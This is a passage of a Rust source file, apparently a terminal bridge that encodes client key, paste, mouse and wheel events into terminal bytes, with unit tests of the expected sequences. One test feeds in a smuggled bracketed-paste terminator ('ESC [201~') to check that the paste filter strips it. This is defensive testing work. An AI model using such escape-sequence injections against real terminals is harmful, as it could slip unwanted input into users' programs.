//! Turning the input events a Rex client sends into the bytes a terminal writes
//! to its program.
//!
//! The event shapes come from the Rex host protocol (`block.event`, and the
//! `key` object that `client.key` documents in full) as the lab server reports
//! it: `0.1.0-preview.25`, API revision 24. The bytes are not guesses either:
//! a real Rex terminal block in the lab encoded each event into a PTY that read
//! its own input back, and the expectations in this file's tests are those
//! measured bytes.
//!
//! Two rules matter for safety. The encoder never logs a key, a text or a byte
//! it produced: a typed password is a key event like any other. And it is the
//! bridge that decides what a key means, from what the program asked for
//! ([`TerminalModes`]), exactly as the terminal block that would normally
//! receive these events does.

use serde_json::Value;

use crate::modes::{MouseEncoding, MouseTracking, TerminalModes};

/// The modifiers a key event reports, as the nine names the schema allows.
///
/// The lock names and the `_side` names never change the encoding; they are
/// parsed so a client that sends them is not refused, and dropped.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Mods {
    shift: bool,
    ctrl: bool,
    alt: bool,
    super_key: bool,
}

impl Mods {
    /// Read a `mods` or `consumed_mods` string, such as `ctrl+shift`.
    ///
    /// An empty string means none. A name the schema does not list is an
    /// error, because it would silently turn a key into another key.
    pub fn parse(text: &str) -> Result<Self, String> {
        let mut mods = Self::default();
        if text.is_empty() {
            return Ok(mods);
        }
        for name in text.split('+') {
            match name {
                "shift" | "shift_side" => mods.shift = true,
                "ctrl" | "ctrl_side" => mods.ctrl = true,
                "alt" | "alt_side" => mods.alt = true,
                "super" | "super_side" => mods.super_key = true,
                "caps_lock" | "num_lock" => {}
                _ => {
                    return Err(
                        "the mods field has a name that is not a modifier; the names are shift, \
                         ctrl, alt, super, caps_lock, num_lock and the four _side names"
                            .to_string(),
                    )
                }
            }
        }
        Ok(mods)
    }

    pub fn shift(&self) -> bool {
        self.shift
    }

    pub fn ctrl(&self) -> bool {
        self.ctrl
    }

    pub fn alt(&self) -> bool {
        self.alt
    }

    pub fn super_key(&self) -> bool {
        self.super_key
    }

    /// Whether any modifier that changes an escape sequence is held.
    fn any(&self) -> bool {
        self.shift || self.ctrl || self.alt || self.super_key
    }

    /// Whether the key carries a modifier that a cursor-key sequence reports
    /// as a parameter. Alt is one of them here, unlike in the text path, where
    /// it becomes a leading ESC.
    fn parameter(&self) -> u8 {
        1 + u8::from(self.shift)
            + 2 * u8::from(self.alt)
            + 4 * u8::from(self.ctrl)
            + 8 * u8::from(self.super_key)
    }

    /// The modifiers that are left after the ones the client already consumed.
    ///
    /// A layout that composes `@` from Option-l plus `l` reports the text `@`
    /// and `consumed_mods: alt`; applying alt again would write `ESC @` for what
    /// the keyboard typed as one character.
    fn without(&self, consumed: &Self) -> Self {
        Self {
            shift: self.shift && !consumed.shift,
            ctrl: self.ctrl && !consumed.ctrl,
            alt: self.alt && !consumed.alt,
            super_key: self.super_key && !consumed.super_key,
        }
    }
}

/// What happened to the key.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Action {
    Press,
    Repeat,
    Release,
}

impl Action {
    fn parse(text: &str) -> Result<Self, String> {
        match text {
            "press" => Ok(Self::Press),
            "repeat" => Ok(Self::Repeat),
            "release" => Ok(Self::Release),
            _ => Err(
                "the action field is not one of the actions: press, repeat, release".to_string(),
            ),
        }
    }
}

/// One key event as the keyboard reported it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeyEvent {
    /// The physical key, named as in the schema, such as `key_a` or `arrow_up`.
    pub key: String,
    pub mods: Mods,
    /// The modifiers the client used to produce [`Self::text`], which must not
    /// apply to it again.
    pub consumed: Mods,
    /// The text the key typed, empty for a key that types nothing.
    pub text: String,
    /// The character the key types without shift, which is what a control key
    /// is computed from, so it follows the keyboard layout.
    pub unshifted: Option<char>,
    pub action: Action,
    pub composing: bool,
}

impl KeyEvent {
    /// Read the payload of a `key` event.
    ///
    /// Every field but `key` may be left out and then means its empty value,
    /// which is what the server's own decoder does for a block event; `mods`
    /// and `action` are checked against their allowed names when present.
    pub fn parse(payload: &Value) -> Result<Self, String> {
        let key = payload
            .get("key")
            .and_then(Value::as_str)
            .ok_or_else(|| "a key event needs its key".to_string())?;
        let mods = payload.get("mods").and_then(Value::as_str).unwrap_or("");
        let consumed = payload
            .get("consumed_mods")
            .and_then(Value::as_str)
            .unwrap_or("");
        let text = payload.get("text").and_then(Value::as_str).unwrap_or("");
        let action = payload
            .get("action")
            .and_then(Value::as_str)
            .unwrap_or("press");
        let composing = payload
            .get("composing")
            .and_then(Value::as_bool)
            .unwrap_or(false);
        // A code point is reported as an integer; anything that is not a
        // character (0, or a value out of range) means "none".
        let unshifted = payload
            .get("unshifted_codepoint")
            .and_then(Value::as_i64)
            .and_then(|code| u32::try_from(code).ok())
            .and_then(char::from_u32);
        Ok(Self {
            key: key.to_string(),
            mods: Mods::parse(mods)?,
            consumed: Mods::parse(consumed)?,
            text: text.to_string(),
            unshifted,
            action: Action::parse(action)?,
            composing,
        })
    }

    /// The modifiers that still apply to what the key typed.
    ///
    /// A client that used a modifier to compose the text (an Option-composed
    /// `@` on a Czech or German Mac layout) reports it as consumed, and the
    /// text already carries what it produced.
    fn text_mods(&self) -> Mods {
        self.mods.without(&self.consumed)
    }
}

/// The characters a control modifier turns into a control byte.
///
/// The table is the one a terminal uses, restricted to the cases a measured key
/// event produced a byte for: `ctrl+i`, `ctrl+m`, `ctrl+[` and `ctrl+-` write
/// nothing, because they would be tab, carriage return, ESC and carriage return
/// again, and a key event must not invent a sequence the program did not get
/// from the keyboard.
fn control_byte(codepoint: char) -> Option<u8> {
    match codepoint {
        // A letter, which is its position in the alphabet. `i` would be a tab
        // and `m` a carriage return, and neither is encoded.
        'a'..='z' => {
            let byte = codepoint as u8 & 0x1f;
            (!matches!(byte, 0x09 | 0x0d)).then_some(byte)
        }
        ' ' | '2' | '@' => Some(0x00),
        '6' | '^' => Some(0x1e),
        '\\' => Some(0x1c),
        ']' => Some(0x1d),
        _ => None,
    }
}

/// The escape sequence of a cursor key, home or end.
///
/// Without a modifier the program's cursor-key mode decides between the CSI and
/// the SS3 form; with one, the sequence always carries the modifier as a
/// parameter and the mode does not matter, which is what the reference encoder
/// does.
fn cursor(final_byte: char, mods: Mods, modes: &TerminalModes) -> Vec<u8> {
    if mods.any() {
        return format!("\x1b[1;{}{final_byte}", mods.parameter()).into_bytes();
    }
    if modes.cursor_keys {
        return format!("\x1bO{final_byte}").into_bytes();
    }
    format!("\x1b[{final_byte}").into_bytes()
}

/// The escape sequence of a key that a tilde code names, such as `insert`.
fn tilde(number: u16, mods: Mods) -> Vec<u8> {
    if mods.any() {
        format!("\x1b[{number};{}~", mods.parameter()).into_bytes()
    } else {
        format!("\x1b[{number}~").into_bytes()
    }
}

/// The escape sequence of a function key.
fn function(number: u16, final_byte: Option<char>, mods: Mods) -> Vec<u8> {
    match final_byte {
        // F1 to F4: SS3 without a modifier, a CSI with one.
        Some(final_byte) => {
            if mods.any() {
                format!("\x1b[1;{}{final_byte}", mods.parameter()).into_bytes()
            } else {
                format!("\x1bO{final_byte}").into_bytes()
            }
        }
        None => tilde(number, mods),
    }
}

/// The `CSI 27 ; modifier ; code ~` form a terminal uses for a modified key
/// that has no sequence of its own, such as ctrl+enter.
fn extended(code: u16, mods: Mods) -> Vec<u8> {
    format!("\x1b[27;{};{code}~", mods.parameter()).into_bytes()
}

/// The character a key types, which is the event's text, or the unshifted code
/// point when a client left the text out.
fn typed(event: &KeyEvent) -> Option<char> {
    if let Some(character) = event.text.chars().next() {
        return Some(character);
    }
    event.unshifted
}

/// Encode one key event into the bytes the program receives.
pub fn encode(event: &KeyEvent, modes: &TerminalModes) -> Vec<u8> {
    // A key that is still part of a composition, such as a dead key or an input
    // method preedit, is not a keystroke yet: a real Rex terminal block received
    // nothing for it, and neither may the program behind this bridge.
    if event.composing {
        return Vec::new();
    }

    // A released key wrote nothing when it was pressed too; the terminal block
    // ignores it, and so does the bridge.
    if event.action == Action::Release {
        return Vec::new();
    }

    // A key that only names a character: what it types is what goes in, and a
    // control or alt modifier still applies to it.
    let named = match event.key.as_str() {
        "enter" | "numpad_enter" => Some('\r'),
        "tab" => Some('\t'),
        "backspace" => Some('\u{7f}'),
        "escape" => Some('\x1b'),
        "space" => Some(' '),
        "numpad_0" | "numpad_insert" => Some('0'),
        "numpad_1" | "numpad_end" => Some('1'),
        "numpad_2" | "numpad_down" => Some('2'),
        "numpad_3" | "numpad_page_down" => Some('3'),
        "numpad_4" | "numpad_left" => Some('4'),
        "numpad_5" => Some('5'),
        "numpad_6" | "numpad_right" => Some('6'),
        "numpad_7" | "numpad_home" => Some('7'),
        "numpad_8" | "numpad_up" => Some('8'),
        "numpad_9" | "numpad_page_up" => Some('9'),
        "numpad_add" => Some('+'),
        "numpad_subtract" => Some('-'),
        "numpad_multiply" => Some('*'),
        "numpad_divide" => Some('/'),
        "numpad_decimal" | "numpad_comma" => Some('.'),
        "numpad_equal" => Some('='),
        _ => None,
    };
    if let Some(character) = named {
        // The four keys that are also control characters, such as Enter or
        // Tab, have their own sequences when a modifier is held.
        if matches!(character, '\r' | '\t' | '\u{7f}' | '\x1b') {
            return encode_control_key(character, event);
        }
        let text_mods = event.text_mods();
        return encode_character(
            character,
            text_mods,
            control_source(character, &event.key, Some(character)),
        );
    }

    // Keys whose sequence depends on which key it is and on the modifiers.
    match event.key.as_str() {
        "arrow_up" => return cursor('A', event.mods, modes),
        "arrow_down" => return cursor('B', event.mods, modes),
        "arrow_right" => return cursor('C', event.mods, modes),
        "arrow_left" => return cursor('D', event.mods, modes),
        "home" => return cursor('H', event.mods, modes),
        "end" => return cursor('F', event.mods, modes),
        "insert" => return tilde(2, event.mods),
        "delete" => return tilde(3, event.mods),
        "page_up" => return tilde(5, event.mods),
        "page_down" => return tilde(6, event.mods),
        "f1" => return function(0, Some('P'), event.mods),
        "f2" => return function(0, Some('Q'), event.mods),
        "f3" => return function(0, Some('R'), event.mods),
        "f4" => return function(0, Some('S'), event.mods),
        "f5" => return function(15, None, event.mods),
        "f6" => return function(17, None, event.mods),
        "f7" => return function(18, None, event.mods),
        "f8" => return function(19, None, event.mods),
        "f9" => return function(20, None, event.mods),
        "f10" => return function(21, None, event.mods),
        "f11" => return function(23, None, event.mods),
        "f12" => return function(24, None, event.mods),
        "f13" => return function(25, None, event.mods),
        "f14" => return function(26, None, event.mods),
        "f15" => return function(28, None, event.mods),
        "f16" => return function(29, None, event.mods),
        "f17" => return function(31, None, event.mods),
        "f18" => return function(32, None, event.mods),
        "f19" => return function(33, None, event.mods),
        "f20" => return function(34, None, event.mods),
        "f21" => return function(42, None, event.mods),
        "f22" => return function(43, None, event.mods),
        "f23" => return function(44, None, event.mods),
        "f24" => return function(45, None, event.mods),
        _ => {}
    }

    // Everything else types its text, and a control modifier turns that text
    // into a control byte. A text of more than one character is not a keystroke
    // but text somebody else chose, such as a composition result, a drop or an
    // input method commit, so it gets the filter a paste gets: no ESC and no
    // control character other than tab, newline and carriage return reach the
    // program. That filter is what this branch says, and nothing else: a
    // single-character text, and a multi-character text with ctrl or alt, take
    // the branches below and keep their own encoding.
    //
    // The text is not framed with the bracketed-paste markers even while the
    // program asks for pastes to be bracketed. A terminal types an input method
    // commit as text and does not bracket it, and the programs that turn
    // bracketed paste on by default (bash 5.1+, zsh, the agent CLIs) would then
    // treat every committed word as a paste.
    //
    // The bytes are the ones the text carries, a newline included: the only
    // measured multi-character text was taken in default modes and written
    // unchanged, and a keystroke that means a line break is Enter, which writes
    // `\r`. The modifiers the client consumed to produce the text do not apply
    // to it again.
    let text_mods = event.text_mods();
    if !text_mods.ctrl() && !text_mods.alt() && event.text.chars().count() > 1 {
        return paste_text(&event.text);
    }
    match typed(event) {
        Some(character) => encode_character(
            character,
            text_mods,
            control_source(character, &event.key, event.unshifted),
        ),
        None => Vec::new(),
    }
}

/// Encode Enter, Tab, Backspace or Escape, which a modifier turns into a
/// sequence of their own instead of a control byte.
///
/// The measured reference: a plain key is its byte, Alt prefixes an escape,
/// shift+Tab is the backtab sequence, and a control, shift or super modifier on
/// Enter gives the `CSI 27 ; modifier ; code ~` form.
fn encode_control_key(character: char, event: &KeyEvent) -> Vec<u8> {
    let code = match character {
        '\r' => 13,
        '\t' => 9,
        '\u{7f}' => 127,
        _ => 27,
    };
    let plain_text_modifiers = !event.mods.ctrl() && !event.mods.alt() && !event.mods.super_key();
    // Shift alone keeps Tab's backtab sequence, which the reference uses too.
    if character == '\t' && event.mods.shift() && plain_text_modifiers {
        return b"\x1b[Z".to_vec();
    }
    // Ctrl+Backspace is the word-erase byte every shell knows, not a sequence.
    if character == '\u{7f}' && event.mods.ctrl() {
        let mut bytes = Vec::new();
        if event.mods.alt() {
            bytes.push(0x1b);
        }
        bytes.push(0x08);
        return bytes;
    }
    if event.mods.ctrl() || event.mods.super_key() || (event.mods.shift() && character == '\r') {
        return extended(code, event.mods);
    }
    if event.mods.alt() {
        let mut bytes = b"\x1b".to_vec();
        bytes.extend_from_slice(character.to_string().as_bytes());
        return bytes;
    }
    character.to_string().into_bytes()
}

/// Encode the character a key types, with the modifiers that apply to it and
/// the character a control modifier is computed from.
fn encode_character(character: char, mods: Mods, control: char) -> Vec<u8> {
    // Shift alone is part of the text the client reported, and so is super
    // (Command on a Mac) when no other modifier is held.
    if !mods.ctrl() && !mods.alt() {
        return character.to_string().into_bytes();
    }
    if mods.ctrl() && mods.alt() {
        // A control byte that would be tab, carriage return or ESC is not
        // invented for a key event, so ctrl+alt on one of those keys writes
        // nothing rather than a bare ESC followed by nothing.
        return match control_byte(control) {
            Some(byte) => vec![0x1b, byte],
            None => Vec::new(),
        };
    }
    if mods.ctrl() {
        return control_byte(control)
            .map(|byte| vec![byte])
            .unwrap_or_default();
    }
    if mods.alt() {
        let mut bytes = b"\x1b".to_vec();
        bytes.extend_from_slice(character.to_string().as_bytes());
        return bytes;
    }
    character.to_string().into_bytes()
}

/// The character a control modifier is computed from.
///
/// The unshifted code point the client reported, so a control key follows the
/// keyboard layout, or the physical letter of the key when it reported none or
/// reported a character outside ASCII: a Cyrillic `с` on `key_c` is still
/// `Ctrl-C`, which is what a terminal does too.
fn control_source(character: char, key: &str, unshifted: Option<char>) -> char {
    match unshifted {
        Some(unshifted) if unshifted.is_ascii() => unshifted,
        _ => physical_letter(key).unwrap_or(character),
    }
}

/// The physical letter a key name carries, if it is one: `key_c` is `c`.
fn physical_letter(key: &str) -> Option<char> {
    let name = key.strip_prefix("key_")?;
    let mut letters = name.chars();
    let letter = letters.next()?;
    letters
        .next()
        .is_none()
        .then(|| letter.to_ascii_lowercase())
}

/// The text of a paste, with the control characters a terminal does not pass
/// through removed.
///
/// This is what makes a bracketed paste safe: a pasted `ESC [ 201 ~` would
/// otherwise close the paste and everything after it would be read as typed
/// input. xterm drops the C0 controls that would move the cursor or start a
/// sequence, keeping tab, newline and carriage return, and drops C1 too.
fn paste_text(text: &str) -> Vec<u8> {
    let mut bytes = Vec::with_capacity(text.len());
    for character in text.chars() {
        let kept = matches!(character, '\t' | '\n' | '\r')
            || (u32::from(character) >= 0x20 && !(0x80..=0x9f).contains(&u32::from(character)));
        if kept {
            let mut buffer = [0u8; 4];
            bytes.extend_from_slice(character.encode_utf8(&mut buffer).as_bytes());
        }
    }
    bytes
}

/// Encode a paste event: the bracketed-paste markers when the program asked for
/// them, and a bare newline turned into a carriage return when it did not.
///
/// The text itself goes through [`paste_text`], so a pasted escape sequence is
/// never read as input.
pub fn paste(text: &str, modes: &TerminalModes) -> Vec<u8> {
    let pasted = paste_text(text);
    if modes.bracketed_paste {
        let mut bytes = b"\x1b[200~".to_vec();
        bytes.extend_from_slice(&pasted);
        bytes.extend_from_slice(b"\x1b[201~");
        return bytes;
    }
    let mut bytes = Vec::with_capacity(pasted.len());
    for byte in pasted {
        if byte == b'\n' {
            bytes.push(b'\r');
        } else {
            bytes.push(byte);
        }
    }
    bytes
}

/// Encode a mouse event, but only when the program asked for mouse reporting.
///
/// A program that did not turn mouse reporting on receives nothing, which is
/// what a terminal does: the click belongs to the client's own selection then.
pub fn mouse(payload: &Value, modes: &TerminalModes) -> Result<Vec<u8>, String> {
    let tracking = modes.mouse;
    if tracking == MouseTracking::Off {
        return Ok(Vec::new());
    }
    let action = payload
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("motion");
    let x = payload
        .get("x")
        .and_then(Value::as_i64)
        .ok_or_else(|| "a mouse event needs its x".to_string())?;
    let y = payload
        .get("y")
        .and_then(Value::as_i64)
        .ok_or_else(|| "a mouse event needs its y".to_string())?;
    if x < 0 || y < 0 {
        return Err("a mouse event needs a position that is not negative".to_string());
    }
    let mods = payload.get("mods").and_then(Value::as_str).unwrap_or("");
    let mods = Mods::parse(mods)?;

    // The button a press or a release names, and what a drag reports for the
    // buttons that are held. A release keeps the button in the SGR encoding and
    // becomes code 3 in the two older ones, which have no other way to say it.
    let named_button = || -> Result<i64, String> {
        match payload.get("button").and_then(Value::as_str) {
            Some("left") | None => Ok(0),
            Some("middle") => Ok(1),
            Some("right") => Ok(2),
            Some("wheel_up") => Ok(65),
            Some("wheel_down") => Ok(64),
            Some(_) => Err(
                "the button field is not one of left, middle, right, wheel_up, \
                             wheel_down"
                    .to_string(),
            ),
        }
    };
    let mut button: i64 = match action {
        "press" | "release" => named_button()?,
        "motion" => {
            // A drag reports the buttons that are held, and only a tracking
            // mode that asks for motion may see one.
            if tracking == MouseTracking::Button {
                return Ok(Vec::new());
            }
            let held = payload.get("buttons").and_then(Value::as_object);
            let mut code = 0;
            let mut any = false;
            if let Some(held) = held {
                for (name, down) in held {
                    if !down.as_bool().unwrap_or(false) {
                        continue;
                    }
                    any = true;
                    code += match name.as_str() {
                        "left" => 0,
                        "middle" => 1,
                        "right" => 2,
                        _ => {
                            return Err("the buttons field names something that is not a mouse \
                                        button"
                                .to_string())
                        }
                    };
                }
            }
            if !any {
                // Mode 1003 reports every motion, a hover included, and a
                // hover is code 35: motion with no button held.
                if tracking == MouseTracking::Any {
                    35
                } else {
                    return Ok(Vec::new());
                }
            } else {
                32 + code
            }
        }
        _ => {
            return Err(
                "the action field is not one of the mouse actions: press, release, motion"
                    .to_string(),
            )
        }
    };
    // The modifier bits of a mouse report: shift 4, alt 8, ctrl 16.
    if mods.shift() {
        button += 4;
    }
    if mods.alt() {
        button += 8;
    }
    if mods.ctrl() {
        button += 16;
    }
    // A release in the two older encodings is code 3, whatever button it was.
    let legacy_button = if action == "release" { 3 } else { button };
    let column = x + 1;
    let row = y + 1;
    match modes.mouse_encoding {
        MouseEncoding::Sgr | MouseEncoding::SgrPixels => {
            let final_byte = if action == "release" { 'm' } else { 'M' };
            Ok(format!("\x1b[<{button};{column};{row}{final_byte}").into_bytes())
        }
        MouseEncoding::Urxvt => {
            Ok(format!("\x1b[{};{};{}M", legacy_button + 32, column, row).into_bytes())
        }
        MouseEncoding::X10 => {
            // The original encoding has one byte per position, offset by 32, so
            // a position past 223 cannot be written at all; a click there is
            // dropped rather than reported as a NUL byte somewhere else.
            if column + 32 > 255 || row + 32 > 255 {
                return Ok(Vec::new());
            }
            let mut bytes = b"\x1b[M".to_vec();
            bytes.push(u8::try_from(legacy_button + 32).unwrap_or(3 + 32));
            bytes.push(u8::try_from(column + 32).unwrap_or(0));
            bytes.push(u8::try_from(row + 32).unwrap_or(0));
            Ok(bytes)
        }
        MouseEncoding::Utf8 => {
            // Mode 1005 is the same three bytes as X10, each written as UTF-8 of
            // the value plus 32, so a position past 223 still fits.
            let mut bytes = b"\x1b[M".to_vec();
            for value in [legacy_button + 32, column + 32, row + 32] {
                let character = char::from_u32(u32::try_from(value).unwrap_or(32)).unwrap_or(' ');
                let mut buffer = [0u8; 4];
                bytes.extend_from_slice(character.encode_utf8(&mut buffer).as_bytes());
            }
            Ok(bytes)
        }
    }
}

/// Encode a wheel event, but only when the program asked for mouse reporting.
///
/// A wheel is a button press in the terminal protocol, and which way is which
/// is not the obvious one: the reference encoder reports a positive vertical
/// delta as button 65 and a negative one as 64. Only a vertical wheel is
/// encoded; a horizontal one writes nothing, which is what the reference did.
pub fn wheel(payload: &Value, modes: &TerminalModes) -> Result<Vec<u8>, String> {
    if modes.mouse == MouseTracking::Off {
        return Ok(Vec::new());
    }
    let delta_y = payload
        .get("delta_y")
        .and_then(Value::as_f64)
        .ok_or_else(|| "a wheel event needs its delta_y".to_string())?;
    if delta_y == 0.0 {
        return Ok(Vec::new());
    }
    let mut event = payload.clone();
    if let Some(fields) = event.as_object_mut() {
        fields.insert("action".to_string(), Value::String("press".to_string()));
        fields.insert(
            "button".to_string(),
            Value::String(
                if delta_y > 0.0 {
                    "wheel_up"
                } else {
                    "wheel_down"
                }
                .to_string(),
            ),
        );
    }
    mouse(&event, modes)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn event(key: &str, mods: &str, text: &str, unshifted: Option<char>) -> KeyEvent {
        KeyEvent {
            key: key.to_string(),
            mods: Mods::parse(mods).expect("mods"),
            consumed: Mods::default(),
            text: text.to_string(),
            unshifted,
            action: Action::Press,
            composing: false,
        }
    }

    fn plain(key: &str) -> KeyEvent {
        event(key, "", "", None)
    }

    fn bytes(event: &KeyEvent, modes: &TerminalModes) -> Vec<u8> {
        encode(event, modes)
    }

    fn text(event: &KeyEvent, modes: &TerminalModes) -> String {
        String::from_utf8_lossy(&encode(event, modes)).into_owned()
    }

    /// Every expectation below is a byte sequence a real Rex terminal block
    /// wrote into a lab PTY for the same event.
    #[test]
    fn printed_keys_type_their_text() {
        let modes = TerminalModes::default();
        assert_eq!(bytes(&event("key_a", "", "a", Some('a')), &modes), b"a");
        assert_eq!(
            bytes(&event("key_a", "shift", "A", Some('a')), &modes),
            b"A"
        );
        assert_eq!(
            text(&event("key_e", "", "\u{e9}", Some('e')), &modes),
            "\u{e9}"
        );
        assert_eq!(
            text(&event("key_e", "", "\u{1f600}", Some('e')), &modes),
            "\u{1f600}"
        );
        assert_eq!(bytes(&plain("space"), &modes), b" ");
        assert_eq!(
            bytes(&event("unidentified", "", "x", Some('x')), &modes),
            b"x"
        );
    }

    #[test]
    fn control_keys_write_the_control_byte() {
        let modes = TerminalModes::default();
        assert_eq!(
            bytes(&event("key_c", "ctrl", "", Some('c')), &modes),
            [0x03]
        );
        assert_eq!(
            bytes(&event("key_d", "ctrl", "", Some('d')), &modes),
            [0x04]
        );
        assert_eq!(
            bytes(&event("key_z", "ctrl", "", Some('z')), &modes),
            [0x1a]
        );
        assert_eq!(
            bytes(&event("key_j", "ctrl", "", Some('j')), &modes),
            [0x0a]
        );
        assert_eq!(
            bytes(&event("key_h", "ctrl", "", Some('h')), &modes),
            [0x08]
        );
        assert_eq!(
            bytes(&event("space", "ctrl", "", Some(' ')), &modes),
            [0x00]
        );
        assert_eq!(
            bytes(&event("digit_2", "ctrl", "", Some('2')), &modes),
            [0x00]
        );
        assert_eq!(
            bytes(&event("digit_6", "ctrl", "", Some('6')), &modes),
            [0x1e]
        );
        assert_eq!(
            bytes(&event("backslash", "ctrl", "", Some('\\')), &modes),
            [0x1c]
        );
        assert_eq!(
            bytes(&event("bracket_right", "ctrl", "", Some(']')), &modes),
            [0x1d]
        );
        // The control byte wins over the text the client also reported.
        assert_eq!(
            bytes(&event("key_a", "ctrl", "a", Some('a')), &modes),
            [0x01]
        );
    }

    /// Tab, carriage return and ESC are what some control keys would produce;
    /// a key event must not invent them, so those keys write nothing.
    #[test]
    fn the_control_keys_that_would_be_a_sequence_write_nothing() {
        let modes = TerminalModes::default();
        for (key, unshifted) in [
            ("key_i", 'i'),
            ("key_m", 'm'),
            ("bracket_left", '['),
            ("minus", '-'),
            ("backquote", '`'),
        ] {
            assert!(
                bytes(&event(key, "ctrl", "", Some(unshifted)), &modes).is_empty(),
                "ctrl+{unshifted} must write nothing"
            );
        }
    }

    #[test]
    fn alt_prefixes_an_escape() {
        let modes = TerminalModes::default();
        assert_eq!(
            bytes(&event("key_a", "alt", "a", Some('a')), &modes),
            b"\x1ba"
        );
        assert_eq!(
            bytes(&event("key_a", "ctrl+alt", "", Some('a')), &modes),
            [0x1b, 0x01]
        );
        assert_eq!(
            bytes(&event("digit_6", "ctrl+alt", "", Some('6')), &modes),
            [0x1b, 0x1e]
        );
        assert_eq!(
            bytes(&event("enter", "alt", "\r", Some('\r')), &modes),
            b"\x1b\r"
        );
        assert_eq!(
            bytes(&event("backspace", "alt", "\x7f", Some('\u{7f}')), &modes),
            b"\x1b\x7f"
        );
        assert_eq!(
            bytes(&event("space", "alt", " ", Some(' ')), &modes),
            b"\x1b "
        );
    }

    #[test]
    fn the_named_keys_write_their_own_sequences() {
        let modes = TerminalModes::default();
        assert_eq!(bytes(&event("enter", "", "\r", Some('\r')), &modes), b"\r");
        assert_eq!(bytes(&event("tab", "", "\t", Some('\t')), &modes), b"\t");
        assert_eq!(
            bytes(&event("backspace", "", "\x7f", Some('\u{7f}')), &modes),
            b"\x7f"
        );
        assert_eq!(bytes(&plain("escape"), &modes), b"\x1b");
        assert_eq!(
            bytes(&event("tab", "shift", "\t", Some('\t')), &modes),
            b"\x1b[Z"
        );
    }

    #[test]
    fn a_modified_enter_carries_its_modifiers() {
        let modes = TerminalModes::default();
        assert_eq!(
            text(&event("enter", "ctrl", "\r", Some('\r')), &modes),
            "\x1b[27;5;13~"
        );
        assert_eq!(
            text(&event("enter", "shift", "\r", Some('\r')), &modes),
            "\x1b[27;2;13~"
        );
        // A control key that a terminal has a byte for keeps it.
        assert_eq!(
            bytes(&event("backspace", "ctrl", "\x7f", Some('\x7f')), &modes),
            [0x08]
        );
        assert_eq!(
            bytes(
                &event("backspace", "ctrl+alt", "\x7f", Some('\x7f')),
                &modes
            ),
            [0x1b, 0x08]
        );
        // A composition result of several characters goes in whole.
        assert_eq!(
            bytes(&event("key_e", "", "\u{103}\u{107}", Some('e')), &modes),
            "\u{103}\u{107}".as_bytes()
        );
    }

    /// A key whose text is more than one character is filtered like a paste.
    ///
    /// A composition result, a drop or an input method commit arrives as one
    /// `key` event carrying the whole text. It is text somebody else chose, so
    /// it is filtered the way a paste is: the ESC inside it goes. It is not
    /// framed with the bracketed-paste markers even when the program asked for
    /// them, because a terminal types a commit as text and does not bracket it,
    /// and the bytes are the text's own, a newline included.
    #[test]
    fn a_multi_character_key_text_goes_through_the_paste_filter() {
        let bracketed = TerminalModes::default().with_bracketed_paste(true);
        let smuggled = event("key_e", "", "a\u{1b}[201~b", Some('e'));
        assert_eq!(
            bytes(&smuggled, &bracketed),
            b"a[201~b".to_vec(),
            "the ESC in a key's text goes, and no marker frames the text"
        );
        assert_eq!(
            bytes(&smuggled, &TerminalModes::default()),
            b"a[201~b".to_vec(),
            "the same bytes without bracketed paste"
        );

        // The whole text goes in, in the bytes the text has: a measured
        // composition result is written unchanged in bracketed modes too.
        assert_eq!(
            bytes(&event("key_e", "", "\u{103}\u{107}", Some('e')), &bracketed),
            "\u{103}\u{107}".as_bytes().to_vec(),
            "a composition result is typed whole, unbracketed"
        );
        assert_eq!(
            bytes(&event("key_e", "", "a\tb\rc", Some('e')), &bracketed),
            b"a\tb\rc".to_vec(),
            "a tab and a carriage return stay"
        );

        // A newline stays a newline: this branch takes the filter only, not the
        // plain-mode rewrite a paste gets.
        assert_eq!(
            bytes(
                &event("key_e", "", "one\ntwo", Some('e')),
                &TerminalModes::default()
            ),
            b"one\ntwo".to_vec(),
            "a key text keeps its newline where a paste would write one\rtwo"
        );

        // Every control character a paste loses is lost here too.
        assert_eq!(
            bytes(
                &event("key_e", "", "\u{7}text\u{9b}", Some('e')),
                &bracketed
            ),
            b"text".to_vec(),
            "a C0 and a C1 control in a key's text are dropped"
        );
    }

    /// A program that turns on application cursor keys gets the SS3 form; with
    /// a modifier the sequence always carries the parameter, and the mode is
    /// ignored, which is what the reference encoder does.
    #[test]
    fn cursor_keys_follow_the_programs_mode_until_a_modifier_decides() {
        let normal = TerminalModes::default();
        let application = TerminalModes::default().with_cursor_keys(true);
        assert_eq!(bytes(&plain("arrow_up"), &normal), b"\x1b[A");
        assert_eq!(bytes(&plain("arrow_up"), &application), b"\x1bOA");
        assert_eq!(bytes(&plain("arrow_left"), &normal), b"\x1b[D");
        assert_eq!(bytes(&plain("arrow_left"), &application), b"\x1bOD");
        assert_eq!(bytes(&plain("home"), &normal), b"\x1b[H");
        assert_eq!(bytes(&plain("home"), &application), b"\x1bOH");
        assert_eq!(bytes(&plain("end"), &normal), b"\x1b[F");
        assert_eq!(bytes(&plain("end"), &application), b"\x1bOF");
        assert_eq!(
            bytes(&event("arrow_up", "ctrl", "", None), &application),
            b"\x1b[1;5A"
        );
    }

    #[test]
    fn every_modifier_combination_of_a_cursor_key_matches_the_reference() {
        let modes = TerminalModes::default();
        for (mods, expected) in [
            ("shift", "\x1b[1;2A"),
            ("alt", "\x1b[1;3A"),
            ("alt+shift", "\x1b[1;4A"),
            ("ctrl", "\x1b[1;5A"),
            ("ctrl+shift", "\x1b[1;6A"),
            ("ctrl+alt", "\x1b[1;7A"),
            ("super", "\x1b[1;9C"),
        ] {
            let key = if mods == "super" {
                "arrow_right"
            } else {
                "arrow_up"
            };
            assert_eq!(
                text(&event(key, mods, "", None), &modes),
                expected,
                "{mods}"
            );
        }
    }

    #[test]
    fn edit_and_page_keys_use_their_tilde_codes() {
        let modes = TerminalModes::default();
        assert_eq!(bytes(&plain("insert"), &modes), b"\x1b[2~");
        assert_eq!(bytes(&plain("delete"), &modes), b"\x1b[3~");
        assert_eq!(bytes(&plain("page_up"), &modes), b"\x1b[5~");
        assert_eq!(bytes(&plain("page_down"), &modes), b"\x1b[6~");
        assert_eq!(
            bytes(&event("delete", "shift", "", None), &modes),
            b"\x1b[3;2~"
        );
        assert_eq!(
            bytes(&event("insert", "ctrl", "", None), &modes),
            b"\x1b[2;5~"
        );
